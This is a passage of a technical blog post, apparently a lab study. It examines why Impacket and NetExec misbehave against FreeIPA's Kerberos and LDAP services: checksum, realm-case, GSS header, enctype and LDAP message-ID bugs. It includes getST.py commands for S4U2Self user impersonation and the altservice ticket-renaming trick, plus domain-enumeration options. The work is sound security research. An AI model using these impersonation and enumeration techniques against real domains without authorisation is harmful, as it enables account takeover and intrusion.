checksum: wrong value        Kerberos SessionError: KRB_AP_ERR_MODIFIED
```

Our AD domain controller does verify the checksum when there is one. It even returns the error that the RFC asks for, which MIT doesn't. If there's no checksum though, it hands over the ticket anyway, so you wouldn't notice anything wrong if you only tested against AD.

Put next to each other:

![Without a checksum, FreeIPA refuses the request but AD still issues a ticket. With a correct one, both issue a ticket. With a wrong one, both refuse](../assets/img/lost-in-another-realm/tgs-checksum.svg)

To fix it, we computed the checksum over the encoded body, using the session key and [key usage 6](https://www.rfc-editor.org/rfc/rfc4120#section-7.5.1:~:text=TGS%2DREQ%20PA%2DTGS%2DREQ%20padata%20AP%2DREQ%20Authenticator%20cksum), before the authenticator gets encrypted:

```python
encodedBody = encoder.encode(tgsReq['req-body'])
start = 2 + (encodedBody[1] & 0x7f if encodedBody[1] & 0x80 else 0)
# ...
authenticator['cksum'] = noValue
authenticator['cksum']['cksumtype'] = checksumType
authenticator['cksum']['checksum'] = make_checksum(checksumType, sessionKey, 6, encodedBody[start:])
```

`start` is there to skip the outer tag that the body has inside the request. When we included the tag, both KDCs rejected the checksum.

Regular requests go through `getKerberosTGS()`, so we started there, but `getST.py -impersonate` kept failing with the same error. It turns out that `getST.py` builds its S4U2Self and S4U2Proxy requests by hand, and so do `getPac.py` and `ticketer.py`. Each of them needs the same fix.

> `getPac.py` is a lost cause even with the checksum. It combines S4U2Self with user-to-user authentication in one request, which AD allows and [MIT Kerberos doesn't](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/kdc/tgs_policy.c#L279-L283).

### Capital Letters Matter

With the checksum added everywhere, we reran the same command:

```plaintext
$ getST.py -k -no-pass -impersonate gatari-test -spn host/dc02.dev.xenon.com \
      dev.xenon.com/HTTP/altsvc-test.dev.xenon.com -dc-ip 10.5.20.4
[*] Requesting S4U2self
[-] Kerberos SessionError: KDC_ERR_POLICY(KDC policy rejects request)

$ getST.py -k -no-pass -impersonate gatari-test -spn host/dc02.dev.xenon.com \
      DEV.XENON.COM/HTTP/altsvc-test.dev.xenon.com -dc-ip 10.5.20.4
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in gatari-test@b'host'_b'dc02.dev.xenon.com'@b'DEV.XENON.COM'.ccache
```

All we changed between the two was the case of the realm. As far as Kerberos is concerned, those are two different realms:

[RFC 4120 *Section 6.1*](https://www.rfc-editor.org/rfc/rfc4120#section-6.1:~:text=Kerberos%20realm%20names%20are%20case%20sensitive)
{: .code-source}

```plaintext
Kerberos realm names are case sensitive.  Realm names that differ
only in the case of the characters are not equivalent.
```

Impacket takes whatever we typed and puts it in the S4U2Self request:

[impacket/examples/getST.py *L479–L481*](https://github.com/fortra/impacket/blob/b2a46ae1/examples/getST.py#L479-L481)
{: .code-source}

```python
paForUserEnc = PA_FOR_USER_ENC()
seq_set(paForUserEnc, 'userName', clientName.components_to_asn1)
paForUserEnc['userRealm'] = self.__domain
```

The KDC only looks up users from its own realm, and `dev.xenon.com` isn't `DEV.XENON.COM`. It therefore assumes that the user belongs to another realm:

[krb5/src/kdc/tgs_policy.c *L310–L318*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/kdc/tgs_policy.c#L310-L318)
{: .code-source}

```c
if (client == NULL && !is_crossrealm) {
    /*
     * The server is asking to impersonate a principal from another realm,
     * using a local TGT.  It should instead ask that principal's realm and
     * follow referrals back to us.
     */
    *status = "S4U2SELF_CLIENT_NOT_OURS";
    return KRB5KDC_ERR_POLICY; /* match Windows error */
}
```

That status is part of the reply, but Impacket doesn't print it, so we had to dig it out ourselves:

```plaintext
[*] Requesting S4U2self
    KRB-ERROR 12 e-text: S4U2SELF_CLIENT_NOT_OURS
[-] Kerberos SessionError: KDC_ERR_POLICY(KDC policy rejects request)
```

> We can't really blame Impacket for this one. S4U2Self comes from Microsoft's specification, which says that `userRealm` ["is not case-sensitive"](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/aceb70de-40f0-4409-87fa-df00ca145f5a#:~:text=is%20not%20case%2Dsensitive). MIT Kerberos is being stricter than it has to be.

The login to a service is another story, as that part is covered by the RFC. Here's the SMB client, which puts the typed domain in the authenticator:

[impacket/smb3.py *L783–L786*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/smb3.py#L783-L786)
{: .code-source}

```python
authenticator = Authenticator()
authenticator['authenticator-vno'] = 5
authenticator['crealm'] = domain
seq_set(authenticator, 'cname', userName.components_to_asn1)
```

On the other end, the service compares it with the realm in the ticket:

[RFC 4120 *Section 3.2.3*](https://www.rfc-editor.org/rfc/rfc4120#section-3.2.3:~:text=of%20the%20client%20from%20the%20ticket%20are%20compared%20against)
{: .code-source}

```plaintext
The name and realm
of the client from the ticket are compared against the same fields in
the authenticator.  If they don't match, the KRB_AP_ERR_BADMATCH
error is returned; normally this is caused by a client error or an
attempted attack.
```

MIT Kerberos compares the two [byte by byte](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/lib/krb5/krb/princ_comp.c#L45-L47). A ticket from `kvno` therefore works fine with stock Impacket, provided that you type the realm in capital letters. [Our script](#same-trick-another-realm) for Samba happened to do so. With `smbclient.py`, the difference looks like this:

```plaintext
$ smbclient.py -k -no-pass DEV.XENON.COM/gatari-test@dc02.dev.xenon.com
# shares
IPC$                      IPC (SPECIAL)   IPC Service (Samba 4.24.5)

$ smbclient.py -k -no-pass dev.xenon.com/gatari-test@dc02.dev.xenon.com
[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE
```

`STATUS_LOGON_FAILURE` doesn't tell us much. Samba does give the real reason, but only to clients that ask for mutual authentication, and Impacket doesn't. We sent the same tokens with and without that option, and threw in the [renamed ticket](#same-trick-another-realm) from earlier:

```plaintext
$ python renamed_reason.py
real cifs ticket, lowercase realm  mutual=False STATUS_LOGON_FAILURE
real cifs ticket, lowercase realm  mutual=True  STATUS_MORE_PROCESSING_REQUIRED  KRB-ERROR 36 KRB_AP_ERR_BADMATCH
host ticket renamed to cifs        mutual=False STATUS_LOGON_FAILURE
host ticket renamed to cifs        mutual=True  STATUS_MORE_PROCESSING_REQUIRED  KRB-ERROR 44 KRB_AP_ERR_BADKEYVER
```

It's the [missing key](#the-missing-key) again. MIT Kerberos tries every key that Samba has, and only looks at the version to pick an error once they've all failed. The `host` key is at version 2, so that's what the renamed ticket asks for, while Samba only has version 1 of the `cifs` key.

> Be careful with this if you're testing the altservice trick yourself. With a lowercase realm, it fails with the same `STATUS_LOGON_FAILURE`, for a reason that has nothing to do with the trick. Check that a real `cifs` ticket works first.

### Does altservice Work Now?

With all of that out of the way, we could go back to what we wanted `getST.py` for. The delegation rule only covers `host` and `ldap`, so the KDC rightly refuses to give us `cifs`:

```plaintext
$ getST.py -k -no-pass -impersonate gatari-test -spn cifs/dc02.dev.xenon.com \
      DEV.XENON.COM/HTTP/altsvc-test.dev.xenon.com -dc-ip 10.5.20.4
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[-] Kerberos SessionError: KDC_ERR_BADOPTION(KDC cannot accommodate requested option)
```

This is the situation that `-altservice` was made for:

```plaintext
$ getST.py -k -no-pass -impersonate gatari-test -spn host/dc02.dev.xenon.com \
      -altservice cifs/dc02.dev.xenon.com DEV.XENON.COM/HTTP/altsvc-test.dev.xenon.com \
      -dc-ip 10.5.20.4
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Changing service from host/dc02.dev.xenon.com@DEV.XENON.COM to cifs/dc02.dev.xenon.com@DEV.XENON.COM
[*] Saving ticket in gatari-test@cifs_dc02.dev.xenon.com@DEV.XENON.COM.ccache
```

Impacket seems happy with it, but it has only renamed the ticket at this point. Samba still has to accept it:

```plaintext
$ smbclient.py -k -no-pass DEV.XENON.COM/gatari-test@dc02.dev.xenon.com
[-] SMB SessionError: code: 0xc000006d - STATUS_LOGON_FAILURE
```

Our next test used a ticket renamed to `ldap` and real tickets as a control:

| Ticket | Used as | Result |
| --- | --- | --- |
| `cifs/dc02` | `cifs/dc02` | Accepted |
| `host/dc02` | `cifs/dc02` | `STATUS_LOGON_FAILURE` |
| `ldap/dc02` | `ldap/dc02` | Accepted, as `gatari-test` |
| `host/dc02` | `ldap/dc02` | `invalidCredentials` |

It's the same result as [before](#same-trick-another-realm), this time with LDAP included. Samba's keytab was back to how FreeIPA installed it, [without the `host` keys](#the-missing-key), and the directory server only ever has its own. A working Impacket makes the ticket easier to get, but it doesn't change [which services accept it](#what-can-be-renamed-to-what).

### LDAP Wants an Envelope

We skipped over something in that table. To get LDAP to accept even a real ticket, we had to fix one more bug:

```plaintext
$ GetADUsers.py -k -no-pass -all dev.xenon.com/gatari-test -dc-ip 10.5.20.4 -dc-host dc02.dev.xenon.com
[-] If the credentials are valid, check the hostname and IP address of KDC. They must match exactly each other.
[-] Error in bindRequest -> invalidCredentials:
```

You can ignore the advice about the hostname and IP address, as both were correct. The lowercase realm is [a problem here too](#capital-letters-matter), but the login also fails with it in capital letters. That's because Impacket sends the Kerberos message on its own:

[impacket/ldap/ldap.py *L492*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/ldap/ldap.py#L492)
{: .code-source}

```python
blob['MechToken'] = encoder.encode(apReq)
```

LDAP uses Kerberos through GSS-API, which expects a short header in front of the message to say which mechanism it's for:

[RFC 4121 *Section 4.1*](https://www.rfc-editor.org/rfc/rfc4121#section-4.1:~:text=All%20context%20establishment%20tokens%20emitted)
{: .code-source}

```plaintext
All context establishment tokens emitted by the Kerberos Version 5
GSS-API mechanism SHALL have the framing described in section 3.1 of
[RFC2743], as illustrated by the following pseudo-ASN.1 structures:
```

The header starts with `0x60` and a length, as described in [RFC 2743](https://www.rfc-editor.org/rfc/rfc2743#section-3.1:~:text=Tag%20for%20%5BAPPLICATION%200%5D%20SEQUENCE), followed by the identifier for Kerberos, and `01 00` for an `AP-REQ`. SMB needs it as well, and Impacket's SMB client does add it:

[impacket/smb3.py *L804–L805*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/smb3.py#L804-L805)
{: .code-source}

```python
blob['MechToken'] = struct.pack('B', ASN1_AID) + asn1encode( struct.pack('B', ASN1_OID) + asn1encode(
    TypesMech['KRB5 - Kerberos 5'] ) + KRB5_AP_REQ + encoder.encode(apReq))
```

The SMB fix dates back to [2017](https://github.com/fortra/impacket/commit/4f5154ab2602cf5e9d5da993324def1cd78538d2#:~:text=Windows%20doesn%27t%20care%20about%20it), and its commit message could have been the summary of this section: "Windows doesn't care about it, but Samba / NetApp servers do." It never made its way to LDAP. MIT Kerberos does accept a message without the header, but only in a mode meant for DCE RPC:

[krb5/src/lib/gssapi/krb5/accept_sec_context.c *L874–L878*](https://github.com/krb5/krb5/blob/krb5-1.21.3-final/src/lib/gssapi/krb5/accept_sec_context.c#L874-L878)
{: .code-source}

```c
/* only DCE_STYLE clients are allowed to send raw AP-REQs */
if (no_encap != ((gss_flags & GSS_C_DCE_STYLE) != 0)) {
    major_status = GSS_S_DEFECTIVE_TOKEN;
    goto fail;
}
```

Side by side, the two clients send this:

![Impacket's SMB client puts a header in front of the ticket, and its LDAP client doesn't. AD accepts both, but FreeIPA refuses the one without a header](../assets/img/lost-in-another-realm/gss-header.svg)

To verify whether the header caused the failure, we took a token that works and changed one thing at a time:

| Change to a working token | LDAP on `dc01` (AD) | LDAP on `dc02` | SMB on `dc01` (AD) | SMB on `dc02` |
| --- | --- | --- | --- | --- |
| None | Accepted | Accepted | Accepted | Accepted |
| Realm in lowercase | Accepted | `invalidCredentials` | Accepted | `STATUS_LOGON_FAILURE` |
| No header | Accepted | `invalidCredentials` | Accepted | `STATUS_LOGON_FAILURE` |

### The Error Is "20"

You might also get a ticket from somewhere else, like the credential cache of an enrolled host. On RHEL, its session key can be of a newer type. [RHEL 9's default policy](https://gitlab.com/redhat-crypto/fedora-crypto-policies/-/blob/57f9ed7f6d490d5957e165d455634bdc9140b8ef/tests/outputs/DEFAULT-krb5.txt#L2) lists the newer AES-SHA2 encryption types first, so we put that list in our own `krb5.conf` and logged in with `kinit`:

```plaintext
$ klist -e
12/24/2026 09:41:08  12/25/2026 09:34:22  krbtgt/DEV.XENON.COM@DEV.XENON.COM
	Etype (skey, tkt): aes256-cts-hmac-sha384-192, aes256-cts-hmac-sha384-192

$ getST.py -k -no-pass -spn ldap/dc02.dev.xenon.com dev.xenon.com/gatari-test -dc-ip 10.5.20.4
20
```

Yes, that's the whole error message. It comes from a Python `KeyError`: `aes256-cts-hmac-sha384-192` is encryption type 20, which was added in [RFC 8009](https://www.rfc-editor.org/rfc/rfc8009#section-7), and Impacket has no entry for it:

[impacket/krb5/crypto.py *L623–L629*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/krb5/crypto.py#L623-L629)
{: .code-source}

```python
_enctype_table = {
    Enctype.DES_MD5: _DESCBC,
    Enctype.DES3: _DES3CBC,
    Enctype.AES128: _AES128CTS,
    Enctype.AES256: _AES256CTS,
    Enctype.RC4: _RC4
}
```

This only applies to the session key (`skey`). The FreeIPA tickets we've used so far were all type 20 as well, but the client never has to open those. It only needs a name for the type, which is what our script [had to add](#same-trick-another-realm) for older versions. As a workaround, `kvno` can take a TGT like this one and request a service ticket with an older session key. `getST.py` still won't work, as it needs the TGT, but Impacket can at least read the service ticket:

```plaintext
$ kvno -e aes256-cts-hmac-sha1-96 ldap/dc02.dev.xenon.com
ldap/dc02.dev.xenon.com@DEV.XENON.COM: kvno = 2

$ klist -e
12/24/2026 10:03:25  12/25/2026 09:07:46  ldap/dc02.dev.xenon.com@DEV.XENON.COM
	Etype (skey, tkt): aes256-cts-hmac-sha1-96, aes256-cts-hmac-sha384-192
```

> Impacket's maintainers know about this one. A Red Hat developer [submitted support for it](https://github.com/fortra/impacket/pull/1684) in 2024, along with the checksum for S4U requests, but it was closed without being merged. One of the maintainers [replied](https://github.com/fortra/impacket/pull/1684#issuecomment-1986367074) that they wouldn't support platforms other than AD in the short to mid term.

### Across the Trust

AD users run into the same bugs when they come in over the [trust](#trusting-active-directory). To get a ticket for a FreeIPA service, they have to go through both KDCs, with the first one referring them to the second:

[RFC 6806 *Section 8*](https://www.rfc-editor.org/rfc/rfc6806#section-8:~:text=The%20client%20will%20use%20this%20referral%20information)
{: .code-source}

```plaintext
The client will use this referral information to request a chain of
cross-realm ticket-granting tickets until it reaches the realm of the
server, and can then expect to receive a valid service ticket.
```

Impacket supports this. When it gets a referral, it calls the same function again with the new realm:

[impacket/krb5/kerberosv5.py *L542–L544*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/krb5/kerberosv5.py#L542-L544)
{: .code-source}

```python
# Let's extract the Ticket, change the domain and keep asking
domain = spn.components[1]
return getKerberosTGS(serverName, domain, kdcHost, r, cipher, newSessionKey, etypes=requestEtypes, timeout=timeout)
```

The second request goes to `dc02`, though, and we already know how that goes. Here it is with `kc-reader`, an AD user:

```plaintext
$ getST.py -debug -k -no-pass -spn ldap/dc02.dev.xenon.com internal.xenon.com/kc-reader
[+] Trying to connect to KDC at INTERNAL.XENON.COM:88
[+] Trying to connect to KDC at DEV.XENON.COM:88
Kerberos SessionError: KRB_AP_ERR_INAPP_CKSUM(Inappropriate type of checksum in message)

$ getST.py -k -no-pass -spn ldap/dc02.dev.xenon.com internal.xenon.com/kc-reader -dc-ip 10.5.10.3
Kerberos SessionError: KDC_ERR_WRONG_REALM(Reserved for future use)
```

The second error has nothing to do with FreeIPA. In the code above, `domain` is updated but `kdcHost` isn't, so with `-dc-ip`, both requests end up at `dc01`, which can't answer for the other realm. Without it, Impacket connects to the name of the realm, so both names have to resolve to their KDCs. We then added the checksum, and got our ticket:

```plaintext
$ getST.py -k -no-pass -spn ldap/dc02.dev.xenon.com internal.xenon.com/kc-reader
[*] Getting ST for user
[*] Saving ticket in kc-reader@b'ldap'_b'dc02.dev.xenon.com'@b'DEV.XENON.COM'.ccache
```

Whether the service lets you in is a different question. Using tickets from `kvno`, stock Impacket could log in to SMB on `dc02` as `kc-reader`, but LDAP refused the same user even with our fixes. We tested OpenLDAP's own client against both servers, in case it was Impacket again:

```plaintext
$ ldapwhoami -Q -N -Y GSSAPI -H ldap://dc02.dev.xenon.com
ldap_sasl_interactive_bind: Invalid credentials (49)

$ ldapwhoami -Q -N -Y GSSAPI -H ldap://dc01.internal.xenon.com
u:internal\kc-reader
```

It wasn't. 389 Directory Server has to map each login to an entry in the directory, and AD users don't have one by default. FreeIPA looks for them among the ID overrides in the Default Trust View, which an administrator has to create for each user:

[install/updates/71-idviews-sasl-mapping.update *L1–L6*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/updates/71-idviews-sasl-mapping.update#L1-L6)
{: .code-source}

```plaintext
dn: cn=ID Overridden Principal,cn=mapping,cn=sasl,cn=config
# ...
default:nsSaslMapBaseDNTemplate: cn=default trust view,cn=views,cn=accounts,$SUFFIX
default:nsSaslMapFilterTemplate: (&(ipaoriginaluid=\1@\2)(objectclass=ipaUserOverride))
```

On `dc02`, the only override there is for another user, `labadmin`. With nothing to map `kc-reader` to, the login fails.

### What to Use Instead

Until these fixes make it upstream, we'd leave the KDC to MIT Kerberos. With `--out-cache`, `kvno` saves a delegated ticket to its own file, under the name of the impersonated user:

```plaintext
$ kvno -U gatari-test -P --out-cache host.ccache host/dc02.dev.xenon.com
host/dc02.dev.xenon.com@DEV.XENON.COM: kvno = 2

$ KRB5CCNAME=host.ccache klist
Default principal: gatari-test@DEV.XENON.COM
```

| Impacket | On FreeIPA |
| --- | --- |
| `getTGT.py` | `kinit`, with `-kt` for a keytab |
| `getST.py -spn` | `kvno` |
| `getST.py -impersonate` | `kvno -U <user> -P` |
| `smbclient.py -k` | The same, with the realm in capital letters |
| LDAP scripts with `-k` | `ldapsearch -Y GSSAPI`, but most of their filters look for AD attributes anyway |

Besides the case of the realm and the [type of the session key](#the-error-is-20), there are two more things to watch out for when you pass these tickets to Impacket. The first is that it treats `KRB5CCNAME` as a plain path, so you'll have to remove the `FILE:` prefix that `klist` shows:

```plaintext
$ KRB5CCNAME=FILE:gatari.ccache getST.py -k -no-pass -spn ldap/dc02.dev.xenon.com \
      dev.xenon.com/gatari-test -dc-ip 10.5.20.4
[Errno 2] No such file or directory: 'FILE:...
```

The second is that `-no-pass` can still count as a password attempt. If `getST.py` can't find a usable ticket, it tries to log in with an empty password, and the KDC treats that like any other wrong one. FreeIPA's default policy [allows six failures](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/kerberos.ldif#L32), so you could lock out an account with a careless loop.

So if a tool based on Impacket gives you `invalidCredentials` or `STATUS_LOGON_FAILURE` on FreeIPA, try the same credentials with `kinit` before you give up on them.

## NetExec Considerations

[NetExec](https://github.com/Pennyw0rth/NetExec/tree/658fa88a) is built on Impacket, so `nxc ldap` has all of the problems above, plus a few of its own. We gave it the valid password of `auditor`, a regular FreeIPA user:

```plaintext
$ nxc ldap dc02.dev.xenon.com -d dev.xenon.com -u auditor -p <password>
[-] Failed to enumerate host info for 10.5.20.4, error: 'configurationNamingContext'
[*] None (name:10) (domain:dev.xenon.com) (signing:Unknown) (channel binding:Unknown) (NTLM:False)
[-] dev.xenon.com\auditor:<password>
```

It couldn't identify the server, so it named it `10`, after the first part of its IP address. It then rejected our password without giving a reason, even though the password was correct.

### Wrong Name, Wrong Login

LDAP servers describe themselves in an entry called the root DSE. The standard defines a few attributes for it, and lets vendors add their own:

[RFC 4512 *Section 5.1*](https://www.rfc-editor.org/rfc/rfc4512#section-5.1:~:text=The%20following%20attributes%20of%20the%20root%20DSE%20are%20defined%20below)
{: .code-source}

```plaintext
The following attributes of the root DSE are defined below.
Additional attributes may be defined in other documents.
...
- namingContexts: naming contexts;
```

NetExec asks for four values that aren't on the standard list. All four are [Microsoft's](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/96f7b086-1ca3-4764-9a08-33f8f7a543db):

[nxc/protocols/ldap.py *L213–L216*](https://github.com/Pennyw0rth/NetExec/blob/658fa88a/nxc/protocols/ldap.py#L213-L216)
{: .code-source}

```python
self.configuration_context = resp_parsed["configurationNamingContext"]
self.forestDN = resp_parsed["rootDomainNamingContext"]
target = resp_parsed["dnsHostName"]
base_dn = resp_parsed["defaultNamingContext"]
```

Here's what we get from `dc02`:

```plaintext
$ ldapsearch -LLL -x -H ldap://dc02.dev.xenon.com -b '' -s base '*' +
...
namingContexts: dc=dev,dc=xenon,dc=com
...
defaultnamingcontext: dc=dev,dc=xenon,dc=com
...
supportedSASLMechanisms: GSS-SPNEGO
supportedSASLMechanisms: GSSAPI
...
vendorVersion: 389-Directory/2.9.0 B2026.322.0000
netscapemdsuffix: cn=ldap://dc=dc02,dc=dev,dc=xenon,dc=com:389
ipaDomainLevel: 1
```

FreeIPA has the last of the four, but NetExec never gets to it. The first lookup fails, and it gives up on the rest, including the base DN.

Next is the login. NetExec defaults to NTLM, which this server turns down at the first message. Our password was never even checked:

```plaintext
Error in bindRequest during the NTLMAuthNegotiate request -> invalidCredentials:
```

We can avoid NTLM with `--simple-bind`, but then Impacket sends the name as `user@domain`:

[impacket/ldap/ldap.py *L536–L541*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/ldap/ldap.py#L536-L541)
{: .code-source}

```python
if '.' in domain:
    bindRequest['name'] = user + '@' + domain
elif domain:
    bindRequest['name'] = domain + '\\' + user
else:
    bindRequest['name'] = user
```

AD [accepts several forms of name](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/6a5891b8-928e-4b75-a4a5-0e3b77eaca52), and this is one of them. The standard only mentions the distinguished name (DN), and that's what FreeIPA expects:

[RFC 4513 *Section 5.1.3*](https://www.rfc-editor.org/rfc/rfc4513#section-5.1.3:~:text=An%20LDAP%20client%20may%20use%20the%20name%2Fpassword)
{: .code-source}

```plaintext
An LDAP client may use the name/password authentication mechanism of
the simple Bind method to establish an authenticated authorization
state by sending a Bind request with a name value (a distinguished
name in LDAP string form [RFC4514] of non-zero length) and specifying
the simple authentication choice containing an OCTET STRING password
value of non-zero length.
```

There's a way around this. The last branch in the code above sends the name exactly as we typed it, so with an empty domain and a full DN, we can log in with stock NetExec:

```plaintext
$ nxc ldap dc02.dev.xenon.com -d '' --simple-bind --port 636 \
      -u uid=auditor,cn=users,cn=accounts,dc=dev,dc=xenon,dc=com -p <password>
[+] \uid=auditor,cn=users,cn=accounts,dc=dev,dc=xenon,dc=com:<password>
```

That leaves the question of why NetExec didn't give a reason for the failed login. NetExec takes the second-to-last word of the error message, and looks it up in a table of Windows error codes:

[nxc/protocols/ldap.py *L53–L59*](https://github.com/Pennyw0rth/NetExec/blob/658fa88a/nxc/protocols/ldap.py#L53-L59)
{: .code-source}

```python
ldap_error_status = {
    "1": "STATUS_NOT_SUPPORTED",
    "533": "STATUS_ACCOUNT_DISABLED",
    "701": "STATUS_ACCOUNT_EXPIRED",
    # ...
    "532": "STATUS_PASSWORD_EXPIRED",
```

[nxc/protocols/ldap.py *L539*](https://github.com/Pennyw0rth/NetExec/blob/658fa88a/nxc/protocols/ldap.py#L539)
{: .code-source}

```python
error_code = str(e).split()[-2][:-1]
```

We tested that line of code with a failed login on each server:

```plaintext
AD, unknown user, simple bind
  message: 'Error in bindRequest -> invalidCredentials: 80090308: LdapErr: DSID-0C090532, comment: AcceptSecurityContext error, data 52e, v4f7c\x00'
  split()[-2][:-1]: '52e'
FreeIPA, wrong password, DN
  message: 'Error in bindRequest -> invalidCredentials: '
  split()[-2][:-1]: '-'
```

This text is what LDAP calls the diagnostic message, and clients aren't supposed to depend on it:

[RFC 4511 *Section 4.1.9*](https://www.rfc-editor.org/rfc/rfc4511#section-4.1.9:~:text=As%20this%20diagnostic%20message%20is%20not)
{: .code-source}

```plaintext
As this diagnostic message is not
standardized, implementations MUST NOT rely on the values returned.
Diagnostic messages typically supplement the resultCode with
additional information.  If the server chooses not to return a
textual diagnostic, the diagnosticMessage field MUST be empty.
```

389 Directory Server leaves it empty. It [only sends the result code](https://github.com/389ds/389-ds-base/blob/389-ds-base-2.9.0/ldap/servers/slapd/back-ldbm/ldbm_bind.c#L87-L88), and writes the reason to its own log. NetExec ends up looking for `-` in its table, finds nothing, and prints nothing.

### Logged In, Nothing Found

Getting the login to work was only half of it. We patched `nxc ldap` until it accepted normal credentials, then asked for the users and the password policy:

```plaintext
$ nxc ldap dc02.dev.xenon.com -u auditor -p <password> --port 636 --users
[+] dev.xenon.com\auditor:<password>

$ nxc ldap dc02.dev.xenon.com -u auditor -p <password> --port 636 --pass-pol
[+] dev.xenon.com\auditor:<password>
[-] No domain password policy found!
```

FreeIPA does have users, but NetExec looks for them with an attribute from AD:

[nxc/protocols/ldap.py *L755*](https://github.com/Pennyw0rth/NetExec/blob/658fa88a/nxc/protocols/ldap.py#L755)
{: .code-source}

```python
search_filter = "(sAMAccountType=805306368)"
```

FreeIPA doesn't know this attribute. You'd expect an error, but that's not how LDAP filters work:

[RFC 4511 *Section 4.5.1.7*](https://www.rfc-editor.org/rfc/rfc4511#section-4.5.1.7:~:text=If%20the%20filter%20evaluates%20to%20FALSE%20or%20Undefined)
{: .code-source}

```plaintext
If the filter evaluates to FALSE or Undefined, then
the entry is ignored for the Search.
...
A filter item evaluates to Undefined when the server would not be
able to determine whether the assertion value matches an entry.
Examples include:
...
- An attribute description in an equalityMatch, substrings,
  greaterOrEqual, lessOrEqual, approxMatch, or extensibleMatch filter
  is not recognized by the server.
```

We sent the same filter with `ldapsearch`, and the server reported success:

```plaintext
$ ldapsearch -x -H ldaps://dc02.dev.xenon.com -b dc=dev,dc=xenon,dc=com '(sAMAccountType=805306368)' dn
...
search: 2
result: 0 Success

# numResponses: 1
```

The one response is the message that ends the search, so we got no entries and no error. To NetExec, this looks the same as a domain without any users. Most of the other options have the same problem:

| Option | Result | Searches for | FreeIPA has |
| --- | --- | --- | --- |
| `--users` | Nothing | `sAMAccountType` | `posixAccount` in `cn=users,cn=accounts` |
| `--groups` | Header only | `objectCategory=group` | `ipaUserGroup` |
| `--computers` | Nothing | `sAMAccountType` | `ipaHost` |
| `--get-sid` | Blank | `objectSid` | `ipaNTSecurityIdentifier` |
| `--pass-pol` | "No domain password policy found!" | `objectClass=domainDNS` | `krbPwdPolicy` in `cn=kerberos` |
| `--find-delegation` | "No entries found!" | `userAccountControl` | Rules in `cn=s4u2proxy,cn=etc` |
| `--kerberoasting`, `--asreproast` | "No entries found!" | `servicePrincipalName`, `userAccountControl` | `krbPrincipalName`, `krbTicketFlags` |

Our tests covered 17 options. The only useful one was `--query`, since you write the filter yourself.

> Be careful with "No entries found!" for `--asreproast` and `--find-delegation`. It's tempting to put that in a report as a good result, but on FreeIPA, NetExec was looking for attributes that aren't there.

### Answers to the Last Question

This problem comes from Impacket rather than NetExec, and it's easy to miss because the output looks fine. We logged in with the DN from before, and asked stock NetExec for the hosts and the groups in one command:

```plaintext
$ nxc ldap 10.5.20.4 ... --query "(objectClass=ipaHost)" "cn fqdn" --groups --port 636
...
-Group-                                  -Members- -Description-
dc02.dev.xenon.com                       0
ci01.dev.xenon.com                       0
dev01.dev.xenon.com                      0
```

If those group names look familiar, it's because they're the hosts from the first search.

The server answers a search with several messages, and marks the end with a final one:

[RFC 4511 *Section 4.5.2*](https://www.rfc-editor.org/rfc/rfc4511#section-4.5.2:~:text=The%20results%20of%20the%20Search%20operation%20are%20returned)
{: .code-source}

```plaintext
The results of the Search operation are returned as zero or more
SearchResultEntry and/or SearchResultReference messages, followed by
a single SearchResultDone message.
```

They don't have to arrive all at once. If the final message isn't in Impacket's first read, you'd expect it to read again, but it sends the whole search again:

[impacket/ldap/ldap.py *L735–L739*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/ldap/ldap.py#L735-L739)
{: .code-source}

```python
while not done:
    response = self.sendReceive(searchRequest, searchControls)
    for message in response:
        searchResult = message['protocolOp'].getComponent()
        if searchResult.isSameTypeWith(SearchResultDone()):
```

`sendReceive()` sends once and reads once:

[impacket/ldap/ldap.py *L967–L969*](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/ldap/ldap.py#L967-L969)
{: .code-source}

```python
def sendReceive(self, request, controls=None):
    self.send(request, controls)
    return self.recv()
```

The server answers each copy of the search, and whatever Impacket doesn't read is still waiting when the next search starts. It could have noticed, as every answer includes the ID of the request it belongs to:

[RFC 4511 *Section 4.1.1.1*](https://www.rfc-editor.org/rfc/rfc4511#section-4.1.1.1:~:text=All%20LDAPMessage%20envelopes%20encapsulating%20responses)
{: .code-source}

```plaintext
All LDAPMessage envelopes encapsulating responses contain the
messageID value of the corresponding request LDAPMessage.
```

Impacket gives each request [a random ID](https://github.com/fortra/impacket/blob/b2a46ae1/impacket/ldap/ldap.py#L903), but doesn't compare it with the one in the answer. We submitted the same search three times on one LDAPS connection, and printed the IDs that came in during the third. There were two of them:

```plaintext
recv() -> [(1392784299, 'searchResEntry')]
recv() -> [(482535989, 'searchResEntry')]
recv() -> [(1392784299, 'searchResEntry')]
recv() -> [(482535989, 'searchResEntry')]
...
recv() -> [(1392784299, 'searchResDone')]
```

With two different searches on the same connection, like the hosts and groups from earlier, it goes like this:

![Impacket asks for the hosts several times but only reads one answer. When it asks for the groups next, the leftover answers come first, so it shows hosts as groups](../assets/img/lost-in-another-realm/ldap-leftovers.svg)

The IDs also show that `dc02` sends each entry separately over LDAPS, so the first read almost never has everything. To see how often this goes wrong, we performed two different searches on one connection, 40 times each:

| Server | Port | Second answer was wrong |
| --- | --- | --- |
| `dc02` (FreeIPA) | 636 | 40 of 40 |
| `dc02` (FreeIPA) | 389 | 15 of 40 |
| `dc01` (AD) | 636 | 0 of 40 |

The bug isn't specific to FreeIPA, but if you only ever test against AD, you might not see it.

### A Protocol of Its Own

